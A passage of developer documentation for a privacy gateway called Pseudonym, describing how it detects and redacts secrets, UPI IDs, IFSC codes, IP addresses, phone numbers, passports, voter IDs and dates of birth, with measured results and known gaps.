| ---------------------- | ------------------------------------------------------------------------------------------- |
| Values                 | How many personal values of that type are labelled                                          |
| Redacted (any type)    | Every character of the value was inside a detection. This is the privacy number             |
| Partly redacted        | Some characters were covered and some were not: a leak, counted as not redacted             |
| Recall (right type)    | Redacted, and recognised as its own type (an Aadhaar as `AADHAAR`, not as a generic number) |
| Precision (right type) | Of the detections of that type, how many covered a value of that type                       |
| F1                     | The usual combination of those two                                                          |
| Over-redactions        | Detections that covered nothing personal. No privacy cost; the text was fine to send        |

Percentages are cut to one decimal, never rounded up, and the counts are
always shown.

### The baseline is the threshold

`eval/baseline.json` holds the counts of the last accepted run. Both
datasets give the same text every time, so:

- a count that gets **worse** fails `npm run eval`. To accept it on purpose:
  `npx tsx eval/run.ts --update --accept "ADR-0xx: why"`; the note and the
  changed counts stay in the file's history;
- a count that gets **better** also fails, until
  `npx tsx eval/run.ts --update` makes it the new floor. That keeps the file
  and the results tables current;
- the tables between the `eval:start` and `eval:end` markers in
  `docs/results.md` (in the README until 2026-12-01, ADR-055) are
  generated from that file. Do not edit them by hand: the run fails if
  they differ.

The held-out set joined the baseline with its first measurement
(`npx tsx eval/run.ts --update --with-held-out`, 2026-09-30). From then on,
changing the file changes the dataset and needs a note.

Commands with a flag call `tsx` directly because `npm run eval -- --update`
does not work in PowerShell: it drops the `--`, and npm keeps the flag.

### What the datasets cannot measure yet

The slot format has no way to write a number in words ("nine eight
seven…"), letters standing in for digits in scanned text (O for 0, l for
1), a postal address or a vehicle number. So none of these is labelled,
measured or detected. Phase 5d (part 5, 2026-10-02) kept them as
documented gaps rather than extending the format: they are listed in
`eval/HELD-OUT-FORMAT.md` ("Not expressible yet") and in the README's
known gaps and threat model. A probe outside the datasets showed what a
letter for a digit does: the value is never recognised as its type, and
is replaced only when 9 or more digits are left in one stretch (208 of
494 Aadhaar numbers, 403 of 500 cards, 0 of 489 mobiles). Short personal identifiers (a
passport or voter ID number, a date of birth) have had detectors since
Phase 5c item 5, but only next to a word naming them; see their section.

## Secrets (Phase 5b, 2026-09-30)

API keys, tokens, private keys and passwords are replaced with
`[SECRET_1]`, `[SECRET_2]`… and restored in the answer like any other
value. The code is `src/detection/secret.ts` (ADR-022).

### Two ways of finding a secret

**1. A known format.** A provider's published prefix, then its alphabet,
at least a minimum length. Found anywhere, with no keyword needed:

| Provider                     | Starts with                                              |
| ---------------------------- | -------------------------------------------------------- |
| OpenAI, Anthropic and others | `sk-` (20+ characters, with a digit or a capital)        |
| GitHub                       | `ghp_`, `gho_`, `ghu_`, `ghs_`, `ghr_`, `github_pat_`    |
| GitLab                       | `glpat-`                                                 |
| AWS access key ID            | `AKIA`, `ASIA`                                           |
| Stripe                       | `sk_live_`, `sk_test_`, `rk_live_`, `rk_test_`, `whsec_` |
| Razorpay                     | `rzp_live_`, `rzp_test_`                                 |
| Slack                        | `xoxb-`, `xoxp-` and the other `xox?-` tokens, `xapp-`   |
| Google                       | `AIza`                                                   |
| npm, Hugging Face            | `npm_`, `hf_`                                            |
| JSON Web Token               | two parts starting `eyJ`, joined by a dot                |
| Private key                  | a `BEGIN … PRIVATE KEY` block, to its END line           |

A key longer than its format is taken whole. A key glued to a letter,
digit or underscore before it is not taken as a key (it is part of some
other token). A Stripe publishable key (`pk_live_…`) is public by design
and left alone.

**2. A keyword assignment.** A credential word directly followed by a
value:

```
password: Monsoon#2024          api_key=a1b2c3
My password is Monsoon#2024     Authorization: Bearer abc123def456
Mera password Barsaat@77 hai    मेरा पासवर्ड Barsaat@77 है
DB_PASSWORD=hunter              "password": "sunshine"
OTP 482913 aaya tha             my ATM PIN is 4821
```

Words: password, passwd, pwd, passphrase, secret, token, bearer, api key,
api secret, api token, access key, secret key, private key, auth token,
पासवर्ड, टोकन. For numeric codes: OTP, PIN, mPIN, CVV, CVC, passcode,
ओटीपी, पिन. Between the word and the value there may be "is", "was",
"hai", "tha", "है", "था", a spaced dash, and `:` or `=`. The value is the
text up to the next blank, without closing punctuation.

### When a value after a keyword is taken

"My password is wrong" looks just like "my password is hunter2". So the
value is taken only when the way it is written says it is one:

| Written as                                            | Taken?                                                                                              |
| ----------------------------------------------------- | --------------------------------------------------------------------------------------------------- |
| after `=` (`password=sunshine`)                       | always                                                                                              |
| in quotes (`password is "sunshine"`)                  | always                                                                                              |
| after `:` and last on its line (`Password: sunshine`) | always                                                                                              |
| anywhere else                                         | only if it looks like a secret: 6+ characters with a digit or one of `@ # $ % ^ & * ! + = ~ \| < >` |
| after OTP, PIN, CVV…                                  | also 3 to 8 digits                                                                                  |

So `My password is wrong`, `Password reset link not received` and `The
token expired yesterday` are left alone.

### What is not found

There is no entropy scanning: Pseudonym does not guess that a string "looks
random". These are sent as written:

- a random string with no known prefix and no credential word before it
  ("I pasted 3f9a… into the chat by mistake");
- a password made only of letters, written in a sentence ("my password is
  sunshine");
- a value that does not directly follow its keyword ("the password for the
  portal is …", "… is my password");
- a header line with the values on the next line (`Name,Password` then
  `priya,…`);
- the rest of a passphrase after its first word;
- credentials inside a URL (`postgres://user:password@host`).

### What it sometimes takes though it is not a secret

- A word standing alone after a keyword and a colon: `Token: expired` on a
  line of its own becomes `Token: [SECRET_1]`.
- Anything with a digit right after a keyword: `password 12/05/2026 ko
badla` takes the date; `pin 560001` takes a postal code.

Both are restored in the answer; the model just does not see them.

### The same secret twice

A secret is compared exactly as written, case included. The same key
twice gets one placeholder; the same letters in another case get another.

## UPI IDs (Phase 5b, 2026-10-01)

A UPI ID (virtual payment address) is a name or a mobile number, `@`, and
the handle of the app or bank that issued it: `<name>@okaxis`,
`<mobile>@ybl`. Each one becomes `[UPI_1]`, `[UPI_2]`… and is restored in
the answer. The code is `src/detection/upi.ts` (ADR-024).

### Known handle: always found

If the handle is on Pseudonym's list, the ID is found wherever it is, with
no keyword needed. The list has 54 handles: Google Pay (`okaxis`,
`okhdfcbank`, `okicici`, `oksbi`), PhonePe (`ybl`, `ibl`, `axl`), Paytm
(`paytm`, `ptyes`, `ptaxis`, `pthdfc`, `ptsbi`), Amazon Pay (`apl`, `yapl`,
`rapl`), BHIM (`upi`), WhatsApp, CRED, Groww, MobiKwik and others, and
banks' own handles (`sbi`, `icici`, `hdfcbank`, `kotak`…). Case does not
matter.

### Any other handle: only with a keyword

`<name>@<handle>` with a handle not on the list has the same shape as
`user@localhost` or `react@latest`, so it is taken only when one of these
words is within 40 characters: UPI, VPA, BHIM, GPay, Google Pay, PhonePe,
Paytm, Amazon Pay, यूपीआई. ("Phone pe" is not one: in Hinglish it also
means "on the phone".)

### UPI ID or email?

| Text                                                      | Found as                     |
| --------------------------------------------------------- | ---------------------------- |
| `<name>@okaxis`                                           | UPI ID                       |
| `My UPI ID is <name>@okaxis.` (full stop after it)        | UPI ID                       |
| `<name>@okaxis.com`, `<name>@paytm.co.in`                 | email (it has a domain)      |
| `<name>@example.com`, even right after "UPI"              | email                        |
| `Pay <name>@ybl and mail <name>@example.com`              | one UPI ID, one email        |
| `<name>@okaxis.In future…` (no space after the full stop) | email, covering the whole ID |

The rule: if what follows the `@` is an email domain (by the email
detector's own pattern), it is an email; otherwise it can be a UPI ID. The
two never claim the same text.

### A mobile number in a UPI ID

`<mobile>@ybl` is one UPI ID, not a phone number plus leftover text: the
phone detector never takes digits glued to `@`. A mobile written with a
space (`<5 digits> <5 digits>@ybl`) is covered whole. In a payment link
(`upi://pay?pa=<id>&…`) only the ID is taken.

### What is not found

- A name at an unknown handle with no keyword nearby.
- The handle of `<mobile>@<unknown handle>` with no keyword: the mobile
  digits are replaced (as a number), the `@handle` is sent.
- `<mobile>.<name>@<unknown handle>`: with no keyword only the mobile is
  replaced; with a UPI keyword the whole ID is (checked 2026-10-16 over 200
  generated cases, with and without the keyword; both cases are also held
  by `test/unit/detection/upi.test.ts`, and the keyword case by the
  evaluation's `contained` shape).
- The payee name in a payment link (`pn=…`): not detected with names off,
  the default; with names on, not measured.

### The same ID twice

Compared without case: `<NAME>@OKAXIS` and `<name>@okaxis` in one request
are one placeholder, restored the first way it was written.

## IFSC codes (Phase 5b, 2026-10-01)

An IFSC (Indian Financial System Code) is the 11-character code of a bank
branch that NEFT, RTGS and IMPS transfers need: four letters for the bank,
a zero, six letters or digits for the branch (`SBIN0` followed by six
more). Each one becomes `[IFSC_1]`, `[IFSC_2]`… and is restored in the
answer. The code is `src/detection/ifsc.ts` (ADR-025).

An IFSC is public (RBI publishes every one) and names a branch, not a
person. Pseudonym redacts it because it is almost always written next to
someone's account number and says where they bank.

### Known bank code: always found

If the first four letters are one of the 260 bank codes on Pseudonym's
list, the IFSC is found wherever it is, with no keyword needed. The list is
every bank with branches in RBI's list of NEFT-enabled branches (updated
2026-09-15), taken from Razorpay's open-source copy of RBI's files because
RBI's own files could not be downloaded. It includes old codes of merged
banks (Andhra Bank, Vijaya Bank…).

The bank codes come from [razorpay/ifsc](https://github.com/razorpay/ifsc),
MIT licence, Copyright (c) 2020 Razorpay. The licence's full text is in
[THIRD-PARTY-NOTICES.md](../THIRD-PARTY-NOTICES.md).

### Any other four letters: only with a keyword

A product code can have the same shape, so an IFSC with an unknown bank
code is taken only when one of these words is within 40 characters: IFSC,
IFS code, NEFT, RTGS, IMPS, branch, आईएफएससी, शाखा. "Bank" is not one.

### Case

Any case: `sbin0001234`, `Sbin0001234` and `SBIN0001234` are the same code,
found the same way, and one placeholder in one request (restored the first
way it was written).

### Next to other values

| Text                                                | Found as                                                           |
| --------------------------------------------------- | ------------------------------------------------------------------ |
| `IFSC SBIN0001234, A/c <account number>`            | one IFSC, one number                                               |
| `SBIN0001234 1234 5678 9012` (digits after a space) | one IFSC covering all of it (over-redaction)                       |
| `password: SBIN0001234`                             | IFSC (the value is redacted either way)                            |
| `<ifsc>@okaxis`, `<ifsc>@example.com`               | one UPI ID, one email: an IFSC touching `@` is part of the address |
| `<ifsc>.x@example.com`                              | one email covering all of it (since ADR-029)                       |
| `api_key=<ifsc>-x7`                                 | one secret covering all of it (since ADR-029)                      |

### What is not found

- An IFSC with an unknown bank code and no keyword nearby.
- A letter O in place of the zero (`SBINO001234`).
- A space or hyphen after the bank code (`SBIN 0001234`, `SBIN-0001234`).
- An IFSC glued to letters or digits (`IFSCSBIN0001234`).

### Measured

On the generated set: 153 of 153 IFSCs redacted, all as IFSC. 6 of 30
IFSC-shaped product codes were redacted too (each one near an IFSC
keyword); 0 of 32 batch codes and 0 of 23 invoice numbers that are one
character off. Held-out: 3 of 3.

(Those were the numbers on 2026-10-01 before the IP part. The IP part
added lookalikes to the generated set, which changes which value lands in
which sentence; on the new set one IFSC with an unknown bank code sits in
a pasted record whose `IFSC` column name is more than 40 characters away,
so it is missed by design and the row reads 152 of 153. The README has the
current numbers.)

## IP addresses (Phase 5b, 2026-10-01)

An IP address (IPv4 such as `203.0.113.5`, IPv6 such as `2001:db8::1`)
becomes `[IP_1]`, `[IP_2]`… and is restored in the answer. The code is
`src/detection/ip.ts`, a parser written for Pseudonym (no library),
ADR-026.

An address is personal data because the internet provider can tell whose
connection used it and when. So public addresses are redacted, and so are
private ones (`10.x`, `172.16–31.x`, `192.168.x`, `fd…`), carrier-grade
NAT (`100.64–127.x`), link-local (`169.254.x`, `fe80::…`) and the
documentation ranges used in examples.

### Left as written

Addresses no single host owns are the same on every machine and say
nothing about anyone:

- `0.0.0.0` and the rest of `0.x` (also Cisco wildcard masks like
  `0.0.0.255`), `::`;
- loopback: `127.0.0.1` and all of `127.x`, `::1`;
- multicast: `224.x` to `239.x`, `ff00::/8`;
- the reserved `240.x` to `255.x`: the broadcast address and every
  netmask (`255.255.255.0`).

No other detector may take one of these for something else either (the
SSDP multicast address passes the Aadhaar checks, and `255.255.255.0`
reads as a phone number), unless the detection runs on past it: then
both are redacted together.

### Only the address

| Written as                 | What the model sees                              |
| -------------------------- | ------------------------------------------------ |
| `203.0.113.5:8080`         | `[IP_1]:8080`                                    |
| `10.0.0.0/8`               | `[IP_1]/8`                                       |
| `http://203.0.113.5/login` | `http://[IP_1]/login`                            |
| `[2001:db8::1]:443`        | `[[IP_1]]:443`                                   |
| `fe80::1%eth0`             | `[IP_1]%eth0`                                    |
| `::ffff:203.0.113.5`       | `[IP_1]` (the same placeholder as `203.0.113.5`) |
| `IPv4 203.0.113.5`         | `IPv4 [IP_1]`                                    |

The same address written two ways (`192.168.001.010` and `192.168.1.10`,
`2001:DB8::1` and `2001:db8:0:0:0:0:0:1`) is one placeholder, restored the
first way it was written. If the model writes `http://[IP_1]/admin` in its
answer, the placeholder stays: values are never restored inside a URL.

### Found only with a keyword

Four numbers right after a version word ("version 2.4.1.12", "build",
"firmware", "संस्करण"…) and IPv6 made only of one- or two-digit groups
(`a::b`, eight pairs like `40:17:23:ff:fe:95:61:08`) are taken only when
"IP", "IPs", "IPv4", "IPv6", "inet", "inet6" or "आईपी" is within 40
characters. A version glued to "v" (`v2.4.1.12`) is never an address. A
version with no word in front cannot be told from an address and is
redacted.

### Next to other values

| Text                                                            | Found as                                                |
| --------------------------------------------------------------- | ------------------------------------------------------- |
| `Server 203.0.113.100 down` (also a valid Pune landline)        | IP                                                      |
| a 12-digit address that passes the Aadhaar checks               | IP                                                      |
| `password: 10.1.2.3`                                            | IP, whole                                               |
| `10.1.2.3@example.com`                                          | one email                                               |
| `10.1.2.3 4567` (digits after a space)                          | one IP covering both (over-redaction)                   |
| `10.1.2.3 10.4.5.6` (two addresses, a space between)            | two placeholders, the space kept between them (ADR-028) |
| `inet 203.0.113.9/24` (address and prefix also read as a phone) | one PHONE covering `203.0.113.9/24` (known limit)       |
| `api_key=10.1.2.3-x7`                                           | one secret covering all of it (since ADR-029)           |

### What is not found

- An address inside a host name (`203.0.113.5.nip.io`, reverse-DNS names).
- An address glued to letters (`x10.1.2.3`) or with a fifth part
  (`10.1.2.3.4`).
- MAC addresses: not a type Pseudonym detects.

### Measured

Generated set, 2026-10-01: 153 of 153 addresses redacted, 149 as IP (the
other 4 are address + prefix read as a phone). 53 over-redactions by IP:
17 link-local and 14 private addresses (on purpose), 20 versions with no
word in front, 2 EUI-64 ids near an IP keyword. Loopback, netmasks,
multicast, times, dates, MAC addresses and versions after a version word
were not touched by IP. Held-out: 2 of 2.

## Mobiles in two groups of five, beside other digits (Phase 5c, 2026-10-01)

People write a mobile as two groups of five (`98xxx xxxxx`). The phone
library reads a stretch of digit groups joined by spaces as one number,
and if the whole stretch is not a valid number it finds nothing inside
it. So until Phase 5c a mobile with any other digits beside it was sent as
written: `Room 3 <mobile>`, `<mobile> 411038`, `Helpline <mobile> 24x7`,
two mobiles side by side, and every mobile of a contact sheet (a name or
label, then two mobiles per row). Since then
`src/detection/spaced-mobile.ts` looks inside such a stretch (ADR-027).

### What counts

Two neighbouring groups of exactly five digits, inside a longer stretch,
that together make a valid Indian number starting 6, 7, 8 or 9 (the mobile
ranges). A stretch that is only the mobile is still the phone library's.
The usual glue rules apply: not straight after a letter, digit, `@` or `+`.

### Tables of numbers

Tables of 5-digit amounts make such pairs by accident. So each line's
digit groups are numbered from the start of the line (every group counts,
even a lone digit or the `91` of `+91`), and a pair is checked against
every other line that has two 5-digit groups in the **same two
positions**:

- if all of them are mobiles too (a contact sheet), the pair is redacted,
  keyword or not;
- if any of them is not (an amount table), the pair is redacted only with
  a phone word nearby ("mobile", "phone", "call", "contact", मोबाइल…).

A line without two 5-digit groups there (a date, an address with a PIN
code, an Aadhaar, an amount written with commas) does not count. Every
kind of line break ends a line: LF, CRLF, CR, U+2028, U+2029.

| Written as                                                        | Result                                            |
| ----------------------------------------------------------------- | ------------------------------------------------- |
| `Room 3 <mobile> is my number.`                                   | redacted (with the `3`, one digit run)            |
| `<mobile> <mobile>`, `<mobile>-<mobile>`                          | both redacted, each its own placeholder (ADR-028) |
| a contact sheet, 2 or more rows, two mobiles per row              | every mobile redacted                             |
| the same with one row starting `+91`, or one row missing a mobile | every mobile redacted                             |
| `Jan 12345 67890 23456` rows with one row holding a mobile pair   | that pair only with a phone word nearby           |
| `65,000 72,000` or `1,25,000` amounts                             | nothing (commas break the groups)                 |

### What it costs

In tables of 5-digit amounts, some amounts are redacted though they are
not mobiles (measured on 200 synthetic tables per layout, detections in
text with nothing personal, before → after): row number + two amounts
116 → 149; three amounts per row 4 → 43; the same with some labels like
`Q1` 5 → 130 (68 of the 200 tables); two rows of three amounts 1 → 151;
two rows of a row number and two amounts 25 → 80. Two 5-digit amounts per
row were already read as a phone before (763, unchanged). The user sees
the real numbers in the reply either way.

### What is still not found

- Two values of other types side by side (an email after `-`, an IFSC
  next to an IPv6 address…): bug-log 35, Phase 5c items 2 and 3.

### Measured

Generated set: main cases unchanged. Shape block: digit-beside 13 → 40
of 40, side-by-side 68 → 80 of 80, contact-sheet 0 → 120 of 120,
misaligned-sheet 12 → 132 of 132. Held-out set: unchanged.

## Two values in one stretch of digits (Phase 5c, 2026-10-01)

Every detection is widened to the whole stretch of digits it touches, so
that no part of a longer number is left visible (ADR-010). Since ADR-028
that widening stops where the next value starts:

| Written as                             | Result                                                                                                           |
| -------------------------------------- | ---------------------------------------------------------------------------------------------------------------- |
| `<mobile> <Aadhaar>` (a space between) | two placeholders, `[PHONE_1] [AADHAAR_1]`                                                                        |
| `<mobile> 7 <Aadhaar>`                 | the `7` goes with the mobile; the Aadhaar has its own placeholder                                                |
| `10.1.2.3-10.1.2.9`                    | `[IP_1]-[IP_2]`                                                                                                  |
| `<IFSC> 2001:db8::…`                   | both redacted (before, the IFSC was sometimes lost)                                                              |
| `<mobile> - <mobile>`                  | sometimes still one placeholder for both: the overlap rule can prefer a reading across the `-` (Phase 5c item 3) |
| `<number>-<number>`, both unbroken     | one generic NUMBER (the safety net joins across hyphens; item 3)                                                 |

Still open (bug-log 35, item 3): an email, UPI ID or JWT right after
another value and a hyphen is sent; rarely, a number followed by `. ` or
`-` and an IPv6 address reads as a card number reaching into the
address, and the rest of the address is sent.

## Phone numbers after "…1234X" (bug-log 36, fixed 2026-10-01)

The phone library reads an "x" (or "xt", "ext") right after a digit as the
start of an extension, and then found nothing in a spaced number written
after it: `<PAN ending in X> 98xxx xxxxx`, `Room1X 022 2xxx xxxx`. Such a
marker is now blanked in the copy of the text the library searches, like a
standalone "x" or "ext" since bug 7. An "x" between digits (`24x7`) or
before an extension's digits (`…6789x123`) is left alone.

## When readings overlap (Phase 5c item 3, 2026-10-01, ADR-029)

Several detectors can read the same text. The order of what decides:

1. A checked value (Verhoeff, Luhn, a known handle…) beats an unchecked one.
2. Then the reading with more letters and digits; spaces, dots and hyphens
   do not count, so a window across `<mobile> - <mobile>` is not "longer".
3. Then the type order (IP, Aadhaar, card, PAN, IFSC, phone, UPI, email,
   secret, number).
4. A reading that wholly contains the winners it touches replaces them.
5. Every other reading that lost keeps what no winner covers.

| Written as                                    | Result                                                                                                       |
| --------------------------------------------- | ------------------------------------------------------------------------------------------------------------ |
| `<PAN>.x@example.com`, `<IFSC>.x@example.com` | one email                                                                                                    |
| `api_key=<IFSC>-x7`, `token: abc-<mobile>`    | one secret                                                                                                   |
| `UPI <mobile>.<name>@<unknown handle>`        | one UPI ID                                                                                                   |
| `<mobile>(12345`, `<mobile>+123`              | the phone, and the joined digits as a number; the bracket or `+` stays text                                  |
| `<Aadhaar>-name@example.com`                  | the Aadhaar, then the email from `name`                                                                      |
| `a@example.com-b.c@example.org`               | both covered; the split may fall inside the first address                                                    |
| `<key>-<key>`                                 | one secret                                                                                                   |
| `<value>-eyJ…` (a JWT)                        | the value, and the JWT                                                                                       |
| `<Aadhaar>. 2001:db8::…`                      | both covered (a card reading may take the Aadhaar and the address's first group; the address keeps the rest) |

Nothing of either value is sent in any of these; a placeholder may cover a
split the writer did not intend. Still not covered: a lone digit and a
space before a long number (`1 23456789(12345` leaves `1`).

## Numbers wrapped onto the next line (Phase 5c item 4, 2026-10-02, ADR-030)

A mail client or a narrow chat window can put a line break inside a number.
Two digit runs on neighbouring lines are read as one number when only this
is between them: up to two spaces, dots or hyphens, one LF or CRLF, up to
two spaces.

| Written as                                               | Result                                                                |
| -------------------------------------------------------- | --------------------------------------------------------------------- |
| `2345 6789`, newline, `0123` (passes the Aadhaar checks) | one Aadhaar, line break included                                      |
| `234567`, newline, `890123` (passes the checks)          | one Aadhaar                                                           |
| a card `#### ####`, newline, `#### ####`                 | one card                                                              |
| the same with a typo                                     | a card only with "card", "debit"… nearby                              |
| `Room 3 2345 6789`, newline, `0123`                      | still one Aadhaar (the window takes the end of the first line)        |
| `98765`, newline, `43210`                                | nothing, unless "mobile", "call"… is nearby: then one phone           |
| `Flat 12`, newline, `<mobile>`, "mobile" nearby          | the mobile only; the flat number stays                                |
| `+1`, newline, `202-555-0143`, "call" nearby             | one phone, country code included (without a keyword: the number only) |
| `234567`, newline, `890123 7`                            | **not found** (unspaced, with a number beside it: known gap)          |
| two halves with a blank line between                     | not joined: two numbers                                               |

Within a line nothing changes. Where a wrapped value contains something
already found on one line (an Amex's first line reads as a landline), the
wrapped value wins and covers both lines. The placeholder replaces the
line break too; restoring puts it back. A wrapped phone and the same phone
on one line get one placeholder.

Cost: lists of short codes (two or three 4-digit codes per line) and lists
of 6-digit numbers one per line are sometimes redacted, because the end of
one line and the start of the next can pass the Aadhaar or card checks.
[Measured results](results.md) lists the measured numbers.

## Passport numbers, voter IDs and dates of birth (Phase 5c item 5, 2026-10-02, ADR-031)

Three short identifiers, each found **only with a word naming it within 40
characters** (before or after). Their shapes alone are not enough, because
the same shapes are everywhere in ordinary business text:

| Type            | Shape                  | Words that count                                                                                       | Placeholder    |
| --------------- | ---------------------- | ------------------------------------------------------------------------------------------------------ | -------------- |
| Passport number | a letter and 7 digits  | passport, passports, पासपोर्ट                                                                          | `[PASSPORT_1]` |
| Voter ID (EPIC) | 3 letters and 7 digits | voter, voters, EPIC, मतदाता, वोटर                                                                      | `[VOTER_1]`    |
| Date of birth   | a real calendar date   | DOB, D.O.B., birth (date of birth, birth date), birthdate, birthday, born, जन्म, जन्मतिथि, janm, janam | `[DOB_1]`      |

Dates are found in these forms: `07/03/1991`, `07-03-1991`, `7.3.1991`,
`07/03/91` (day first, or month first when only that reading is a real
date), `1991-03-07` (year first), `7 March 1991`, `07-Mar-1991`,
`7th March, 1991`, `March 7, 1991`. "Real" means the day exists in that
month (no 30 February; 29 February only in a leap year) and a four-digit
year is between 1900 and 2099. The code is `src/detection/passport.ts`,
`voter.ts` and `dob.ts`; the words are in `context.ts`.

Upper and lower case are the same passport or voter ID (one placeholder).
A date of birth is one value however it is spaced or capitalised, but
`07/03/1991` and `7 March 1991` are two values: `03/07/1991` means a
different day to different writers, so Pseudonym does not turn dates into
a calendar key.

A model that rewrites `[PASSPORT_1]` as `PASSPORT_1` or `Passport_1` still
gets the value back. `Passport 1`, `Voter 1` and `DOB 1` are left as
written: they are ordinary text ("Passport 1 of 2").

| Text                                            | Result                                   |
| ----------------------------------------------- | ---------------------------------------- |
| `Passport no: <number>`                         | one PASSPORT                             |
| `Model <letter and 7 digits> is back in stock.` | nothing                                  |
| `Voter ID: <ID> Order: ORD<7 digits>`           | two VOTER (the order code is the cost)   |
| `DOB: <date> Joined: <date>`                    | two DOB (the joining date is the cost)   |
| `I ordered it on <date> at 14:35.`              | nothing                                  |
| `DOB: <date>-<Aadhaar>`                         | one DOB and one AADHAAR; nothing visible |

What is not caught: any of the three with no word naming it nearby (by
design); a passport number with a space after its letter; voter IDs in
the older state formats; a date without its year, with spaces around a
numeric date's separators (`07 / 03 / 1991`), with a time glued to it
(`1991-03-07T10:00`), or with a month named in another language.

### Measured

Generated set, shape block `short-id` (153 of each type among codes and
dates of the same shapes): 305 of 459 redacted, before 1. With the right
type: passport 93, voter ID 103, date of birth 108. The misses are in
sentences that name no type, by design. 25 over-redactions, all codes or
dates within 40 characters of a real value's keyword. A probe of 200
messages per layout found nothing redacted in invoice lines, order mails
and log lines without such a word, and the neighbouring code or date
redacted every time with one (ADR-031 has the table).

## What restoration leaves as a placeholder: the echo measurement (Phase 5d part 3, 2026-10-02, ADR-033)

Restoration safety (Phase 2, Phase 4a) keeps some placeholders as they
are: inside a URL, a markdown link or image target, after `[label]:`, in a
quoted HTML attribute, after an unclosed `<` target or `="`, and before a
host name. Each one is a value the user does not get back. `npm run eval`
now measures how often, in the best case: every message of both datasets
is redacted and then restored as if the model had repeated it word for
word.

The **echo table** has one column per part (generated main cases, the
`in-markup` shape, the other shapes, the held-out set) and one row per
rule. "Messages back exactly" restores with the safety rules switched off
and compares with the message the user wrote; a value written twice in
two ways comes back in its first form (the "later mention" row), and
anything else would be a bug ("not restored correctly", 0 today).

What it showed on 2026-10-02:

- ordinary text loses almost nothing: 7 of 1,667 placeholders in the
  generated main cases, all IP addresses inside `http://…/login`;
- values written inside a URL, a link target or an HTML attribute stay
  placeholders, as intended: 66 of 98 in the `in-markup` shape;
- an email inside a URL's query or path was detected together with the
  URL's host and path (bug-log 49): no leak, but the model saw
  `https:[EMAIL_1]` instead of the URL. Fixed the same day (ADR-034): an
  address's local part now stops at `/`, `=` and `?`, so the address is
  taken alone and `in-markup` keeps 72 of 98 placeholders (26 restored).
  The price: an address that really has one of those characters before
  its `@` (`a/b@example.com`, legal but never issued) is redacted only
  from the character after it, and `a/` is sent;
- digits joined by a bracket (`1234567890(12345`) become
  `[NUMBER_1]([NUMBER_2]`, and the second stays a placeholder because
  `](` looks like a link;
- the held-out set (counts only): 4 of 70 left, 2 in a quoted HTML
  attribute and 2 in a URL.

For code that restores answers itself: `restore(text, mapping, options,
counts)` and `new StreamRestorer(mapping, options, counts)` take an
optional `RestoreCounts` (`emptyRestoreCounts()`) and add to it; the
restored text is the same with or without it. The gateway never passes
one.

## What a real model does with placeholders (Phase 5d part 4, 2026-10-02, ADR-017)

Measured once with the demo model, `qwen3:4b-instruct-2507-q4_K_M`, on
Ollama 0.35.0: 15 tasks, each asking the model to repeat every value it
was given, sent twice (placeholder instruction on, then off), temperature
0, a fixed seed. 34 values per setting: a small sample.

| Instruction | Values | Restored | Held back by safety | Rewritten | Dropped | Invented |
| ----------- | ------ | -------- | ------------------- | --------- | ------- | -------- |
| On          | 34     | 30       | 0                   | 0         | 4       | 0        |
| Off         | 34     | 32       | 2                   | 0         | 0       | 0        |

So the instruction is now **off by default**
(`PSEUDONYM_PLACEHOLDER_INSTRUCTION=false`); set it to `true` to try it
with another model. Without it the model often writes `EMAIL_1` without
brackets, which restoration reads. Code such as `API_KEY = "[SECRET_1]"`
keeps its placeholder: a quoted value after `=` counts as an HTML
attribute for restoration safety.

To run the measurement again (Ollama running, the model pulled; about 4
minutes on this machine):

```powershell
npx tsx scripts/measure-rewrites.ts --model qwen3:4b-instruct-2507-q4_K_M --answers $env:TEMP\rewrite-answers
```

It rewrites `eval/model-rewrites.json` (counts and placeholder forms only)
and puts the model's raw answers, which hold placeholders only, in the
`--answers` folder. Thinking models are not recommended: `qwen3:4b` takes
minutes per answer on a CPU, and with `reasoning_effort: "none"` its
reasoning lands in the answer itself.

## Phase 6b step 3 — person names in the request path (2026-10-03)

(As written at step 3. Names became usable in step 4b: see "Person names", below.)

Names are wired into the gateway, but **the name model is not built in
yet**, so names cannot be used: with `PSEUDONYM_NAMES=true` the gateway
refuses to start (`NameStartupError`, `NAME_MODEL_LOAD_FAILED`). With it
unset or `false`, nothing changes, with one exception: text you type that
already looks like a person placeholder (`[PERSON_1]`, `[person 2]`) is now
treated like every other placeholder-shaped text: it goes out as
`[LITERAL_1]` and comes back exactly as you typed it.

What names on will do (ADR-037):

- Before anything is sent, the name finder reads every piece of your
  request's text (each message, then each stop sequence) and finds the
  names in it. They are replaced like every other value:
  `[PERSON_1]`, `[PERSON_2]`, and restored in the answer, streamed or not.
  The same name written in another case or spacing is one placeholder;
  "Asha" and "Asha Rao" are two.
- A name written more than one way comes back in the form it first
  appeared, so its capitalisation or spacing can change in the answer.
  Every other type works the same way (an email, PAN, card number, UPI ID,
  IP address or date of birth), except secrets, which never share a
  placeholder across case and so always come back exactly as written.
- If the names cannot be found, the request is refused with a 503
  (`name_detection_unavailable`) and **never sent without them**: the
  model failed, did not answer in time, is busy with too many requests, or
  has crashed. After a crash every request is refused and `GET /health`
  answers 503 `{"status":"unhealthy"}` until the gateway is restarted; it
  does not restart the model by itself. Health is also 503 while the model
  is still busy with a call that has run past the timeout (nothing can be
  served meanwhile), and ok again when that call ends.
- The model's restoration rules are the usual ones: `[PERSON_1]` in any
  case and `PERSON_1` / `Person_1` are restored; `Person 1` is not (it is
  ordinary English).

`GET /health` exists with names off too, and answers 200 `{"status":"ok"}`.

Two leaks found in this step were fixed the same day (bug-logs 58 and
59), with names on or off: a value glued to text shaped like a placeholder
(`password: [PAN_1]xyz789!`) used to be sent whole and is now redacted
around the placeholder (`password: [LITERAL_1][SECRET_1]`); and part of a
value that shared one written character with a neighbouring value after
normalisation (an email right after a `½` that a card number took) is no
longer dropped.

## Phase 6b step 4a — the name runtime and the model files (2026-10-07)

(As written at step 4a. Names became usable in step 4b: see "Person names", below.)

Names still cannot be used: the part that runs the model is not built yet
(step 4b), so `PSEUDONYM_NAMES=true` still refuses to start. What exists now
is how the runtime and the model get onto a machine, and the checks that
make sure they are the ones that were measured (ADR-036).

**The runtime** (`onnxruntime-node` 1.30.0, `@huggingface/tokenizers`
0.2.0) is an optional dependency, pinned exactly. `npm install` and
`npm ci` install it (about 303 MB on Windows); with names off it is never
loaded. To run the built gateway without it, install with
`npm ci --omit=optional --omit=dev` after `npm run build`. Do not use
`--omit=optional` for a development checkout. It omits every optional
package, including the platform binaries of the build and test tools, and
esbuild's install script then fetches its own binary with a separate
`npm install` of its own: a download that is not in `package-lock.json`,
so no integrity hash checks it, and the checkout ends up running code
nothing verified. That is the reason not to use it. The visible symptom
